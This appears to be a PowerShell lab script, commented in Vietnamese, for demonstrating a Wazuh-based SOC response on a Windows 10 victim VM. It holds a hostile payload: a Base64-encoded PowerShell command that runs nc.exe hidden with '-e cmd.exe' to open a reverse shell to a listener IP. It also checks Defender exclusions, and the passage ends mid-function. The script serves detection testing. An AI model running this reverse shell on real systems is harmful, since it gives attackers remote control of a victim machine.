<#
.SYNOPSIS
    Script kiem thu Man 3 (Victim Windows 10) voi nc.exe va Threat Intel cong dong.

.DESCRIPTION
    Ho tro 3 che do:
      - Prepare : Pre-flight check toan bo moi truong Win10 (PS 5.1, Admin, WazuhSvc, AR .exe,
                  Defender exclusions, trang thai co lap, listener reachability, SHA-256 & TI check).
      - Run     : Xac nhan thuc thi payload Base64 (UTF-16LE), theo doi va xac minh bang chung that
                  cua 3 tang phan ung (kill-process, quarantine-file, Phase 2 keep_isolated).
      - Cleanup : Don dep tien trinh/file sot giua cac lan quay demo va nhac nguong cooldown/rate-limit.

.NOTES
    Pure ASCII, LF line endings, PowerShell 5.1 (Windows 10 Desktop) compatible.
    Yeu cau chay voi quyen Administrator tren VM Victim Windows 10.
#>

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateSet("Prepare", "Run", "Cleanup")]
    [string]$Mode,

    [string]$StagingDir = "C:\LabStaging\",

    [string]$ToolPath = "C:\LabStaging\nc.exe",

    [string]$TargetDir = "C:\Users\victim2\Downloads\",

    [string]$TargetFileName = "nc.exe",

    [string]$ListenerIP = "192.168.63.199",

    [ValidateRange(1, 65535)]
    [int]$ListenerPort = 4444,

    [ValidateRange(1, 3600)]
    [int]$WaitTimeoutSeconds = 300,

    [ValidateRange(1, 60)]
    [int]$PollIntervalSeconds = 5
)

# ============================================================================
# 0. HANG SO & HAM TIEN ICH
# ============================================================================

$ProtectedIPs = @(
    "0.0.0.0",
    "127.0.0.1",
    "192.168.63.1",     # gateway lab / Ollama host
    "192.168.63.134",   # pfSense WAN / target web proxy
    "192.168.63.138",   # Reserved lab VM
    "192.168.171.1",    # gateway pfSense LAN
    "192.168.171.2",    # pfSense management / API
    "192.168.171.34",   # Wazuh Manager & SOC Server
    "192.168.214.1",
    "192.168.214.10",   # Victim Linux Server
    "192.168.45.1",
    "192.168.45.10",    # Victim Windows 10 (asset IP)
    "192.168.45.17",    # Victim Windows 10 (live agent IP)
    "192.168.1.1"
)

# Dong bo voi ProtectedNames / ProtectedProcessNames trong kill-process.cs & quarantine-file.cs
$ProtectedProcessNames = @(
    'system', 'system idle process', 'idle', 'registry', 'memcompression',
    'smss', 'csrss', 'wininit', 'winlogon', 'services', 'lsass', 'lsaiso',
    'svchost', 'sshd', 'explorer', 'cmd', 'powershell', 'pwsh', 'conhost',
    'dwm', 'sihost', 'taskhostw', 'taskmgr', 'runtimebroker', 'regedit', 'mmc',
    'dllhost', 'rundll32', 'spoolsv', 'searchindexer', 'audiodg', 'fontdrvhost',
    'userinit', 'ctfmon', 'werfault', 'wudfhost', 'msiexec', 'trustedinstaller',
    'ossec-agent', 'ossec-agentd', 'wazuh-agent', 'wazuh-execd', 'wazuh-agentd',
    'msmpeng', 'msmpsvc', 'mpdefendercoreservice', 'nissrv',
    'securityhealthservice', 'securityhealthsystray', 'smartscreen'
)

# Dong bo voi _EXECUTABLE_EXTENSIONS (Windows subset) trong agent/tools/wazuh_tools.py
$ExecutableExtensions = @('.exe', '.com', '.scr', '.bat', '.cmd')

$WazuhArDir = "C:\Program Files (x86)\ossec-agent\active-response"
$WazuhArBin = Join-Path $WazuhArDir "bin"
$WazuhArLog = Join-Path $WazuhArDir "active-responses.log"
$WazuhIsoStateFile = Join-Path $WazuhArDir "iso_state.json"
$WazuhQuarantineDir = "C:\Program Files (x86)\ossec-agent\quarantine"

function Test-IsAdministrator {
    $identity = [Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = New-Object Security.Principal.WindowsPrincipal($identity)
    return $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Test-PrivateIP {
    param([string]$IP)

    $ipObj = $null
    if (-not [System.Net.IPAddress]::TryParse($IP, [ref]$ipObj)) {
        return $false
    }
    if ($ipObj.AddressFamily -ne [System.Net.Sockets.AddressFamily]::InterNetwork) {
        return $false
    }

    $b = $ipObj.GetAddressBytes()
    if ($b[3] -eq 0 -or $b[3] -eq 255) {
        return $false
    }

    if ($b[0] -eq 10) { return $true }
    if ($b[0] -eq 192 -and $b[1] -eq 168) { return $true }
    if ($b[0] -eq 172 -and $b[1] -ge 16 -and $b[1] -le 31) { return $true }

    return $false
}

function Test-ProtectedIP {
    param([string]$IP)
    return $ProtectedIPs -contains $IP
}

function Assert-SafePathString {
    param(
        [string]$Value,
        [string]$ParamName
    )

    if ([string]::IsNullOrWhiteSpace($Value)) {
        throw "ABORT: Tham so $ParamName rong."
    }
    if ($Value -match '\.\.') {
        throw "ABORT: Tham so $ParamName '$Value' chua '..' (path traversal)."
    }
    if ($Value.Contains("'")) {
        throw "ABORT: Tham so $ParamName '$Value' chua dau nhay don (') khong hop le."
    }
    if ($Value -match '[\x00-\x1f\x7f;|&`$<>"]') {
        throw "ABORT: Tham so $ParamName '$Value' chua ky tu cam hoac shell injection."
    }
}

function Normalize-FullDir {
    param([string]$Path)
    return ([IO.Path]::GetFullPath($Path).TrimEnd('\', '/') + '\')
}

function Assert-SafeInputs {
    Write-Host "[*] Kiem tra quyen Admin va an toan dau vao..." -ForegroundColor Cyan

    if (-not (Test-IsAdministrator)) {
        throw "ABORT: Script yeu cau quyen Administrator (mo PowerShell -> Run as administrator)."
    }

    if (-not (Test-PrivateIP -IP $ListenerIP)) {
        throw "ABORT: IP listener '$ListenerIP' khong phai dia chi host hop le trong dai Private RFC1918 (hoac la .0/.255)."
    }

    if (Test-ProtectedIP -IP $ListenerIP) {
        throw "ABORT: IP listener '$ListenerIP' nam trong danh sach ProtectedIPs. Dung IP listener phu khac."
    }

    Assert-SafePathString -Value $StagingDir -ParamName "StagingDir"
    Assert-SafePathString -Value $ToolPath -ParamName "ToolPath"
    Assert-SafePathString -Value $TargetDir -ParamName "TargetDir"
    Assert-SafePathString -Value $TargetFileName -ParamName "TargetFileName"

    $script:StagingDirNorm = Normalize-FullDir -Path $StagingDir
    $script:TargetDirNorm  = Normalize-FullDir -Path $TargetDir
    $script:ToolPathNorm   = [IO.Path]::GetFullPath($ToolPath)

    $allowedFimPaths = @(
        "C:\Users\victim2\Downloads\",
        "C:\Users\victim2\Desktop\"
    )

    $stagingLow = $script:StagingDirNorm.ToLowerInvariant()
    $toolDirLow = (Normalize-FullDir -Path ([IO.Path]::GetDirectoryName($script:ToolPathNorm))).ToLowerInvariant()
    foreach ($p in $allowedFimPaths) {
        $pLow = $p.ToLowerInvariant()
        if ($stagingLow.StartsWith($pLow) -or $toolDirLow.StartsWith($pLow)) {
            throw "ABORT: StagingDir/ToolPath khong duoc nam trong vung giam sat FIM ($($allowedFimPaths -join ', '))."
        }
    }

    $targetLow = $script:TargetDirNorm.ToLowerInvariant()
    $isAllowedTarget = $false
    foreach ($p in $allowedFimPaths) {
        if ($targetLow.StartsWith($p.ToLowerInvariant())) {
            $isAllowedTarget = $true
            break
        }
    }
    if (-not $isAllowedTarget) {
        throw "ABORT: TargetDir '$($script:TargetDirNorm)' khong nam trong vung FIM duoc phep ($($allowedFimPaths -join ', '))."
    }

    if ($TargetFileName -match '[\\/]') {
        throw "ABORT: TargetFileName '$TargetFileName' chua path separator ('\' hoac '/'). Chi duoc truyen ten file."
    }
    if ($TargetFileName -match '[ .]$') {
        throw "ABORT: TargetFileName '$TargetFileName' ket thuc bang dau cham hoac khoang trang."
    }

    $ext = [IO.Path]::GetExtension($TargetFileName).ToLowerInvariant()
    if ($ExecutableExtensions -notcontains $ext) {
        throw "ABORT: Phan mo rong '$ext' khong thuoc danh sach executable Windows duoc phep ($($ExecutableExtensions -join ', '))."
    }

    $baseName = [IO.Path]::GetFileNameWithoutExtension($TargetFileName).ToLowerInvariant()
    if ($ProtectedProcessNames -contains $baseName) {
        throw "ABORT: Basename '$baseName' trung ProtectedProcessNames (kill-process.cs / quarantine-file.cs se tu choi)."
    }

    Write-Host "[+] Tat ca kiem tra an toan dau vao va quyen Admin deu PASS." -ForegroundColor Green
}

function Get-ArLogLines {
    if (-not (Test-Path $WazuhArLog)) {
        return @()
    }
    try {
        return @(Get-Content -Path $WazuhArLog -ErrorAction Stop)
    }
    catch {
        return @()
    }
}

function Get-QuarantineSnapshot {
    $names = @{}
    if (-not (Test-Path $WazuhQuarantineDir)) {
        return $names
    }
    try {
        Get-ChildItem -Path $WazuhQuarantineDir -File -ErrorAction Stop | ForEach-Object {
            $names[$_.Name] = $true
        }
    }
    catch { }
    return $names
}

function Find-NewQuarantineArtifact {
    param(
        [hashtable]$BaselineNames,
        [string]$FileName
    )
    if (-not (Test-Path $WazuhQuarantineDir)) {
        return $null
    }
    $suffix = ("_" + $FileName + ".quarantined").ToLowerInvariant()
    try {
        $matches = @(
            Get-ChildItem -Path $WazuhQuarantineDir -File -ErrorAction Stop | Where-Object {
                (-not $BaselineNames.ContainsKey($_.Name)) -and ($_.Name.ToLowerInvariant().EndsWith($suffix))
            } | Sort-Object -Property LastWriteTimeUtc -Descending
        )
        if ($matches.Count -gt 0) {
            return $matches[0]
        }
    }
    catch { }
    return $null
}

# ============================================================================
# 1. CHE DO PREPARE (PRE-FLIGHT CHECK)
# ============================================================================

function Invoke-Prepare {
    Write-Host "`n=== CHE DO PREPARE (PRE-FLIGHT CHECK) ===" -ForegroundColor Yellow

    $psEdition = if ($PSVersionTable.ContainsKey("PSEdition")) { $PSVersionTable.PSEdition } else { "Desktop" }
    Write-Host "[i] PowerShell version: $($PSVersionTable.PSVersion) ($psEdition)" -ForegroundColor DarkGray

    if (-not (Test-Path $script:StagingDirNorm)) {
        New-Item -ItemType Directory -Path $script:StagingDirNorm -Force | Out-Null
        Write-Host "[+] Da tao thu muc staging: $($script:StagingDirNorm)" -ForegroundColor Green
    } else {
        Write-Host "[i] Thu muc staging da ton tai: $($script:StagingDirNorm)"
    }

    if (-not (Test-Path $script:TargetDirNorm)) {
        throw "ABORT: Thu muc dich '$($script:TargetDirNorm)' khong ton tai. Kiem tra lai profile victim2."
    }
    Write-Host "[+] Thu muc dich ton tai: $($script:TargetDirNorm)" -ForegroundColor Green

    if (-not (Test-Path $script:ToolPathNorm)) {
        throw "ABORT: Khong tim thay binary tai '$($script:ToolPathNorm)'. Dat nc.exe vao thu muc staging truoc."
    }
    $fileInfo = Get-Item $script:ToolPathNorm
    Write-Host "[+] Tim thay binary: $($fileInfo.FullName) ($($fileInfo.Length) bytes)" -ForegroundColor Green

    # Kiem tra WazuhSvc
    $svc = Get-Service -Name "WazuhSvc" -ErrorAction SilentlyContinue
    if ($null -eq $svc) {
        Write-Host "[!] CANH BAO: Khong tim thay service WazuhSvc." -ForegroundColor Red
    } elseif ($svc.Status -ne "Running") {
        Write-Host "[!] CANH BAO: WazuhSvc dang o trang thai '$($svc.Status)' (can 'Running')." -ForegroundColor Red
    } else {
        Write-Host "[+] WazuhSvc dang Running." -ForegroundColor Green
    }

    # Kiem tra du 5 AR binaries
    $requiredAr = @("quarantine-file.exe", "restore-file.exe", "kill-process.exe", "isolate-endpoint.exe", "unisolate-endpoint.exe")
    foreach ($arName in $requiredAr) {
        $arPath = Join-Path $WazuhArBin $arName
        if (Test-Path $arPath) {
            $fi = Get-Item $arPath
            Write-Host "[+] AR binary OK: $arName ($($fi.Length) bytes, $($fi.LastWriteTime.ToString('yyyy-MM-dd HH:mm')))" -ForegroundColor DarkGray
        } else {
            Write-Host "[!] CANH BAO: Thieu AR binary tai '$arPath'." -ForegroundColor Red
        }
    }

    # Kiem tra trang thai co lap tu Man 2B
    if (Test-Path $WazuhIsoStateFile) {
        Write-Host "[!] CANH BAO: Phat hien '$WazuhIsoStateFile' - may Win10 co the dang bi CO LAP mang! Hay mo co lap truoc khi quay Man 3." -ForegroundColor Red
    } else {
        Write-Host "[+] Khong thay file iso_state.json (may khong bi ket co lap)." -ForegroundColor Green
    }

    # Kiem tra Windows Defender ExclusionPath
    try {
        $mpPref = Get-MpPreference -ErrorAction Stop
        $exclusions = @($mpPref.ExclusionPath | Where-Object { -not [string]::IsNullOrWhiteSpace($_) })
        foreach ($needPath in @($script:StagingDirNorm, $script:TargetDirNorm, $WazuhQuarantineDir)) {
            $needClean = $needPath.TrimEnd('\').ToLowerInvariant()
            $covered = $false
            foreach ($ex in $exclusions) {
                $exClean = $ex.TrimEnd('\').ToLowerInvariant()
                if ($needClean -eq $exClean -or $needClean.StartsWith($exClean + '\')) {
                    $covered = $true
                    break
                }
            }
            if ($covered) {
                Write-Host "[+] Defender Exclusion OK: $needPath" -ForegroundColor Green
            } else {
                Write-Host "[!] Luu y Defender: '$needPath' chua thay trong ExclusionPath (Defender co the chan nc.exe truoc khi Wazuh/SOC xu ly)." -ForegroundColor Yellow
            }
        }
    }
    catch {
        Write-Host "[i] Khong doc duoc Get-MpPreference ($($_.Exception.Message))." -ForegroundColor DarkGray
    }

    # Kiem tra file/tien trinh sot
    $targetFullPath = Join-Path $script:TargetDirNorm $TargetFileName
    $targetProcName = [IO.Path]::GetFileNameWithoutExtension($TargetFileName)
    if (Test-Path $targetFullPath) {
        Write-Host "[!] CANH BAO: '$targetFullPath' da ton tai - hay chay -Mode Cleanup truoc khi quay." -ForegroundColor Yellow
    }
    if (@(Get-Process -Name $targetProcName -ErrorAction SilentlyContinue).Count -gt 0) {
        Write-Host "[!] CANH BAO: Tien trinh '$targetProcName' dang chay - hay chay -Mode Cleanup truoc khi quay." -ForegroundColor Yellow
    }

    # Kiem tra ICMP toi ListenerIP (khong cham TCP port de tranh an mat phien nc -lvnp)
    if (Test-Connection -ComputerName $ListenerIP -Count 1 -Quiet) {
        Write-Host "[+] Ket noi toi ListenerIP $ListenerIP`: OK (hay dam bao Kali phu dang mo listener tren port $ListenerPort)." -ForegroundColor Green
    } else {
        Write-Host "[!] CANH BAO: Ping toi ListenerIP $ListenerIP khong phan hoi (kiem tra mang hoac firewall tren Kali phu)." -ForegroundColor Yellow
    }

    $hash = (Get-FileHash -Path $script:ToolPathNorm -Algorithm SHA256).Hash.ToLowerInvariant()
    Write-Host "`n[*] SHA-256 cua binary (lowercase):" -ForegroundColor Cyan
    Write-Host $hash -ForegroundColor White

    Write-Host "`n[*] Sao chep lenh sau va chay tren SOC Server (192.168.171.34) de kiem tra TI:" -ForegroundColor Cyan
    $tiCmd = "docker exec soc-ai-agent python3 -c `"from tools.threat_intel_tools import tool_check_file_hash; print(tool_check_file_hash('$hash'))`""
    Write-Host $tiCmd -ForegroundColor White

    Write-Host "`n[!] LUU Y:" -ForegroundColor Yellow
    Write-Host "    - Khong goi API /api/misp de tu nap hash vao MISP Vault." -ForegroundColor Yellow
    Write-Host "    - TI_CACHE luu ben vung trong agent/data/ti_cache.json; neu muon quay canh goi API tuoi, hay xoa key `"hash:$hash`" trong agent/data/ti_cache.json truoc khi restart soc-ai-agent." -ForegroundColor Yellow
    Write-Host "`n=== PREPARE HOAN TAT ===" -ForegroundColor Green
}

# ============================================================================
# 2. CHE DO RUN (3-LAYER VERIFICATION)
# ============================================================================

function Invoke-Run {
    Write-Host "`n=== CHE DO RUN (KICH HOAT MAN 3) ===" -ForegroundColor Yellow

    if (-not (Test-Path $script:ToolPathNorm)) {
        throw "ABORT: Binary nguon '$($script:ToolPathNorm)' khong ton tai. Chay -Mode Prepare truoc."
    }

    $targetFullPath = Join-Path $script:TargetDirNorm $TargetFileName
    $targetProcName = [IO.Path]::GetFileNameWithoutExtension($TargetFileName)

    if ((Test-Path $targetFullPath) -or (@(Get-Process -Name $targetProcName -ErrorAction SilentlyContinue).Count -gt 0)) {
        throw "ABORT: Phat hien file '$targetFullPath' hoac tien trinh '$targetProcName' con sot tu lan chay truoc. Chay -Mode Cleanup truoc."
    }

    if (Test-Path $WazuhIsoStateFile) {
        Write-Host "[!] CANH BAO: Phat hien '$WazuhIsoStateFile' - may dang bi co lap, ket noi nguoc ve $ListenerIP co the bi chan!" -ForegroundColor Yellow
    }

    $runId = [Guid]::NewGuid().ToString("N").Substring(0, 8)
    $statusFile = Join-Path $script:StagingDirNorm ("stage3_status_" + $runId + ".txt")
    $logFile = Join-Path $script:StagingDirNorm "stage3.log"

    $arLogStartLines = (Get-ArLogLines).Count
    $preQuarantineNames = Get-QuarantineSnapshot

    # Dat Copy-Item + Start-Sleep + Start-Process ngay dau de Live Stream Web GUI (decoded[:100]) thay ngay nc.exe,
    # dong thoi cho Wazuh FIM 2s tinh SHA-256 truoc khi nc.exe chay va khoa handle file.
    $innerCommand = @"
try { Copy-Item '$($script:ToolPathNorm)' '$targetFullPath' -Force -EA Stop; Start-Sleep 2; `$p = Start-Process '$targetFullPath' @('-e','cmd.exe','$ListenerIP','$ListenerPort') -WindowStyle Hidden -PassThru -EA Stop; "OK:${runId}:`$(`$p.Id)" | Out-File '$statusFile' -Encoding ascii } catch { "ERR:${runId}:`$(`$_.Exception.Message)" | Out-File '$statusFile' -Encoding ascii; exit 1 }
"@.Trim()

    $bytes = [System.Text.Encoding]::Unicode.GetBytes($innerCommand)
    $encodedCommand = [System.Convert]::ToBase64String($bytes)

    Write-Host "`n--- LENH GOC (TRUOC KHI MA HOA) ---" -ForegroundColor Cyan
    Write-Host $innerCommand -ForegroundColor White
    Write-Host "`n--- CHUOI BASE64 (UTF-16LE) ---" -ForegroundColor Cyan
    Write-Host $encodedCommand -ForegroundColor White
    Write-Host "`n[!] Chuoi Base64 nay se duoc AI giai ma bang tool_decode_base64. Doi chieu ket qua tren Web GUI." -ForegroundColor Yellow

    $confirmation = Read-Host "`nBan co chac muon thuc thi payload? (yes/no)"
    if ($confirmation -ne "yes") {
        Write-Host "[i] Da huy thuc thi." -ForegroundColor Yellow
        return
    }

    $sw = $null
    try {
        Write-Host "`n[*] Dang thuc thi powershell.exe -EncodedCommand (RunId: $runId)..." -ForegroundColor Cyan
        $proc = Start-Process -FilePath "powershell.exe" `
            -ArgumentList "-NoProfile", "-EncodedCommand", $encodedCommand `
            -PassThru -WindowStyle Hidden

        Write-Host "[+] Da spawn powershell.exe con (PID: $($proc.Id)). Cho xac nhan khoi tao payload..." -ForegroundColor Green
        $procFinished = $proc.WaitForExit(12000)
        $proc.Refresh()

        $statusLine = ""
        if (Test-Path $statusFile) {
            $statusLine = [string](Get-Content -Path $statusFile -ErrorAction SilentlyContinue | Select-Object -First 1)
            $statusLine = $statusLine.Trim()
        }

        if (-not $procFinished) {
            throw "ABORT: Tien trinh powershell.exe con (PID $($proc.Id)) khong thoat trong 12s (status='$statusLine')."
        }
        if ($proc.ExitCode -ne 0 -or (-not ($statusLine -match "^OK:${runId}:(\d+)$"))) {
            throw "ABORT: Khoi tao payload that bai (exit=$($proc.ExitCode), status='$statusLine'). Kiem tra Defender hoac listener."
        }

        $launchedPid = [int]$Matches[1]
        ("[$runId] executed PID=$launchedPid at $(Get-Date -Format o)") | Out-File -FilePath $logFile -Append -Encoding ascii
        Write-Host "[+] Child PowerShell da khoi tao '$TargetFileName' thanh cong (PID: $launchedPid)." -ForegroundColor Green
        Write-Host "[i] Kiem tra listener tren Kali phu ($ListenerIP`:$ListenerPort) de xac nhan phien ket noi." -ForegroundColor Yellow

        $waitMinutes = [math]::Round($WaitTimeoutSeconds / 60, 1)
        Write-Host "`n[*] Cho toi da ${WaitTimeoutSeconds}s (~${waitMinutes} phut) de xac minh 3 tang phan ung that cua SOC (poll moi ${PollIntervalSeconds}s)..." -ForegroundColor Cyan

        $sw = [System.Diagnostics.Stopwatch]::StartNew()
        $sawProc = $false
        $earlyExitWarned = $false
        $killLogged = $false
        $quarantineLogged = $false
        $lockLogged = $false
        $phase1DoneAt = $null
        $lastHeartbeatSec = -30

        $newArLines = @()
        $quarantineArtifact = $null
        $killConfirmed = $false
        $quarantineConfirmed = $false
        $phase2LockConfirmed = $false

        while ($true) {
            $elapsed = [int][math]::Floor($sw.Elapsed.TotalSeconds)
            $targetProcsNow = @(Get-Process -Name $targetProcName -ErrorAction SilentlyContinue)
            $fileExistsNow = Test-Path $targetFullPath

            if ($targetProcsNow.Count -gt 0) { $sawProc = $true }

            $allArLines = Get-ArLogLines
            if ($allArLines.Count -gt $arLogStartLines) {
                $newArLines = @($allArLines[$arLogStartLines..($allArLines.Count - 1)])
            } elseif ($allArLines.Count -lt $arLogStartLines) {
                $newArLines = $allArLines
            } else {
                $newArLines = @()
            }
            $arText = $newArLines -join "`n"

            $arKillSeen = $arText -match 'kill-process\.exe:.*KILLED|quarantine-file\.exe:.*TERMINATED locking process'
            $killConfirmed = ($targetProcsNow.Count -eq 0) -and ($sawProc -or $arKillSeen)

            if ($null -eq $quarantineArtifact) {
                $quarantineArtifact = Find-NewQuarantineArtifact -BaselineNames $preQuarantineNames -FileName $TargetFileName
            }
            $quarantineConfirmed = (-not $fileExistsNow) -and ($null -ne $quarantineArtifact)
            $phase2LockConfirmed = (Test-Path $WazuhIsoStateFile) -and ($arText -match 'isolate-endpoint\.exe:.*mode=lock-isolation')

            if ($targetProcsNow.Count -eq 0 -and (-not $sawProc) -and (-not $arKillSeen) -and (-not $earlyExitWarned)) {
                Write-Host "[!] [${elapsed}s] Tien trinh '$targetProcName' da tat ngay sau khi chay (co the listener chua mo hoac AR kill qua nhanh) - tiep tuc cho log AR / quarantine xac minh..." -ForegroundColor Yellow
                $earlyExitWarned = $true
            }

            if ($killConfirmed -and (-not $killLogged)) {
                Write-Host "[+] [${elapsed}s] Xac nhan tien trinh '$targetProcName' da bi dung (sawProc=$sawProc, arKillLog=$arKillSeen)." -ForegroundColor Green
                $killLogged = $true
            }
            if ($quarantineConfirmed -and (-not $quarantineLogged)) {
                Write-Host "[+] [${elapsed}s] Xac nhan file '$targetFullPath' da bi cach ly -> '$($quarantineArtifact.Name)'." -ForegroundColor Green
                $quarantineLogged = $true
            }
            if ($phase2LockConfirmed -and (-not $lockLogged)) {
                Write-Host "[+] [${elapsed}s] Xac nhan Phase 2 keep_isolated (mode=lock-isolation & iso_state.json)." -ForegroundColor Green
                $lockLogged = $true
            }

            if ($killConfirmed -and $quarantineConfirmed -and $phase2LockConfirmed) {
                Write-Host "[+] [${elapsed}s] Xac nhan du 3 tang phan ung Endpoint. Ket thuc cho." -ForegroundColor Green
                break
            }

            if ($killConfirmed -and $quarantineConfirmed) {
                if ($null -eq $phase1DoneAt) {
                    $phase1DoneAt = $elapsed
                    Write-Host "[i] [${elapsed}s] Phase 1 (Kill + Quarantine) hoan tat; cho them toi da 60s cho Phase 2 keep_isolated..." -ForegroundColor Cyan
                } elseif (($elapsed - $phase1DoneAt) -ge 60) {
                    Write-Host "[!] [${elapsed}s] Da cho them 60s sau Phase 1, dung polling de in bao cao." -ForegroundColor Yellow
                    break
                }
            }

            if ($sw.Elapsed.TotalSeconds -ge $WaitTimeoutSeconds) {
                Write-Host "[!] [${elapsed}s] Het thoi gian cho (${WaitTimeoutSeconds}s)." -ForegroundColor Yellow
                break
            }

            if (($elapsed - $lastHeartbeatSec) -ge 30) {
                $procState = if ($targetProcsNow.Count -gt 0) { "RUNNING (PID: $($targetProcsNow.Id -join ','))" } else { "STOPPED" }
                $fileState = if ($fileExistsNow) { "PRESENT" } else { "REMOVED" }
                $qState = if ($null -ne $quarantineArtifact) { "FOUND" } else { "PENDING" }
                $isoState = if ($phase2LockConfirmed) { "LOCKED" } else { "PENDING" }
                Write-Host "[*] [${elapsed}s / ${WaitTimeoutSeconds}s] Process=$procState | File=$fileState | Quarantine=$qState | Phase2Lock=$isoState" -ForegroundColor DarkGray
                $lastHeartbeatSec = $elapsed
            }

            $remaining = [int][math]::Ceiling($WaitTimeoutSeconds - $sw.Elapsed.TotalSeconds)
            $sleepSec = if ($remaining -lt $PollIntervalSeconds) { $remaining } else { $PollIntervalSeconds }
            if ($sleepSec -gt 0) {
                Start-Sleep -Seconds $sleepSec
            }
        }
        $sw.Stop()

        Write-Host "`n--- BAO CAO XAC MINH THAT 3 TANG ---" -ForegroundColor Cyan

        # Tang 1: Kill Process
        $finalProcs = @(Get-Process -Name $targetProcName -ErrorAction SilentlyContinue)
        if ($finalProcs.Count -gt 0) {
            Write-Host "[!] Tang 1 (!kill-process): THAT BAI - '$targetProcName' VAN DANG CHAY (PIDs: $($finalProcs.Id -join ', '))." -ForegroundColor Red
        } elseif ($killConfirmed) {
            Write-Host "[+] Tang 1 (!kill-process): XAC NHAN DA DUNG '$targetProcName'." -ForegroundColor Green
        } else {
            Write-Host "[!] Tang 1 (!kill-process): CHUA CO BANG CHUNG - tien trinh khong con chay nhung khong thay sawProc hay log kill AR." -ForegroundColor Yellow
        }
        $killLines = @($newArLines | Where-Object { $_ -match 'kill-process\.exe:|TERMINATED locking process' })
        foreach ($kl in $killLines) { Write-Host "    AR: $kl" -ForegroundColor DarkGray }

        # Tang 2: Quarantine File + Metadata + icacls
        $fileStillThere = Test-Path $targetFullPath
        if ($null -eq $quarantineArtifact) {
            $quarantineArtifact = Find-NewQuarantineArtifact -BaselineNames $preQuarantineNames -FileName $TargetFileName
        }
        if (-not $fileStillThere -and $null -ne $quarantineArtifact) {
            Write-Host "[+] Tang 2 (!quarantine-file): XAC NHAN DA CACH LY -> $($quarantineArtifact.FullName)" -ForegroundColor Green
            $metaPath = $quarantineArtifact.FullName + ".meta.json"
            if (Test-Path $metaPath) {
                Write-Host "    [+] Meta JSON OK: $metaPath" -ForegroundColor DarkGray
            } else {
                Write-Host "    [!] Thieu file .meta.json: $metaPath" -ForegroundColor Yellow
            }
            $icaclsOut = @(& icacls.exe $quarantineArtifact.FullName 2>$null | Select-Object -First 4)
            foreach ($line in $icaclsOut) {
                if (-not [string]::IsNullOrWhiteSpace($line)) {
                    Write-Host "    icacls: $($line.Trim())" -ForegroundColor DarkGray
                }
            }
        } elseif ($fileStillThere) {
            Write-Host "[!] Tang 2 (!quarantine-file): THAT BAI - '$targetFullPath' VAN CON trong thu muc dich!" -ForegroundColor Red
        } else {
            Write-Host "[!] Tang 2 (!quarantine-file): CHUA XAC NHAN - file khong con trong Downloads nhung khong tim thay ban sao moi trong '$WazuhQuarantineDir'." -ForegroundColor Yellow
        }
        $qLines = @($newArLines | Where-Object { $_ -match 'quarantine-file\.exe:' })
        foreach ($ql in $qLines) { Write-Host "    AR: $ql" -ForegroundColor DarkGray }

        # Tang 3: Phase 2 Isolation Lock + Network block probe
        $isoLines = @($newArLines | Where-Object { $_ -match 'isolate-endpoint\.exe:' })
        if ($phase2LockConfirmed) {
            Write-Host "[+] Tang 3 (Phase 2 keep_isolated): XAC NHAN DA KHOA MANG (iso_state.json + mode=lock-isolation)." -ForegroundColor Green
        } elseif (Test-Path $WazuhIsoStateFile) {
            Write-Host "[i] Tang 3 (Phase 2 keep_isolated): Co iso_state.json nhung chua thay dong mode=lock-isolation moi trong AR log." -ForegroundColor Yellow
        } else {
            Write-Host "[!] Tang 3 (Phase 2 keep_isolated): CHUA THAY iso_state.json (co the Agent bi chan rate-limit hoac chua chay Phase 2)." -ForegroundColor Yellow
        }
        foreach ($il in $isoLines) { Write-Host "    AR: $il" -ForegroundColor DarkGray }

        $gwReachable = Test-Connection -ComputerName "192.168.45.1" -Count 1 -Quiet
        if (-not $gwReachable) {
            Write-Host "    [+] Network check (ping 192.168.45.1): BLOCKED (dung trang thai co lap)." -ForegroundColor Green
        } else {
            Write-Host "    [i] Network check (ping 192.168.45.1): REACHABLE (mang chua bi khoa hoac gateway chan ICMP khac quy tac)." -ForegroundColor Yellow
        }

        if (Test-Path $logFile) {
            $runLogLines = @(Get-Content -Path $logFile | Where-Object { $_ -match "\[$runId\]" })
            if ($runLogLines.Count -gt 0) {
                Write-Host "`n[i] Log thuc thi lan nay ($logFile):" -ForegroundColor DarkGray
                foreach ($rl in $runLogLines) { Write-Host "    $rl" -ForegroundColor DarkGray }
            }
        }

        if ($killConfirmed -and $quarantineConfirmed -and $phase2LockConfirmed) {
            Write-Host "`n=== RUN HOAN TAT (3/3 TANG VERIFIED) ===" -ForegroundColor Green
        } else {
            Write-Host "`n=== RUN KET THUC (KIEM TRA CHI TIET PHAN UNG O TREN) ===" -ForegroundColor Yellow
        }
    }
    finally {
        if ($null -ne $sw -and $sw.IsRunning) { $sw.Stop() }
        if (Test-Path $statusFile) {
            Remove-Item -Path $statusFile -Force -ErrorAction SilentlyContinue
        }
    }
}

# ============================================================================
# 3. CHE DO CLEANUP (DON DEP GIUA CAC TAKE DEMO)
# ============================================================================

function Invoke-Cleanup {
    Write-Host "`n=== CHE DO CLEANUP ===" -ForegroundColor Yellow

    $targetFullPath = Join-Path $script:TargetDirNorm $TargetFileName
    $targetProcName = [IO.Path]::GetFileNameWithoutExtension($TargetFileName)

    $procs = @(Get-Process -Name $targetProcName -ErrorAction SilentlyContinue)
    if ($procs.Count -gt 0) {
        $procs | Stop-Process -Force -ErrorAction SilentlyContinue
        Write-Host "[+] Da dung $($procs.Count) tien trinh '$targetProcName'." -ForegroundColor Green
    } else {
        Write-Host "[i] Khong co tien trinh '$targetProcName' dang chay."
    }

    if (Test-Path $targetFullPath) {
        Remove-Item -Path $targetFullPath -Force -ErrorAction SilentlyContinue
        Write-Host "[+] Da xoa file sot: $targetFullPath" -ForegroundColor Green
    } else {
        Write-Host "[i] Khong co file sot tai $targetFullPath."
    }

    Get-ChildItem -Path $script:StagingDirNorm -Filter "stage3_status_*.txt" -ErrorAction SilentlyContinue | ForEach-Object {
        Remove-Item -Path $_.FullName -Force -ErrorAction SilentlyContinue
    }

    if (Test-Path $WazuhIsoStateFile) {
        Write-Host "[!] LUU Y: Van con '$WazuhIsoStateFile' - hay mo co lap qua Web GUI (Human Gate) hoac unisolate-endpoint truoc khi quay take moi." -ForegroundColor Yellow
    } else {
        Write-Host "[+] Khong con iso_state.json." -ForegroundColor Green
    }

    if (Test-Path $WazuhQuarantineDir) {
        $qCount = @(Get-ChildItem -Path $WazuhQuarantineDir -Filter "*.quarantined" -ErrorAction SilentlyContinue).Count
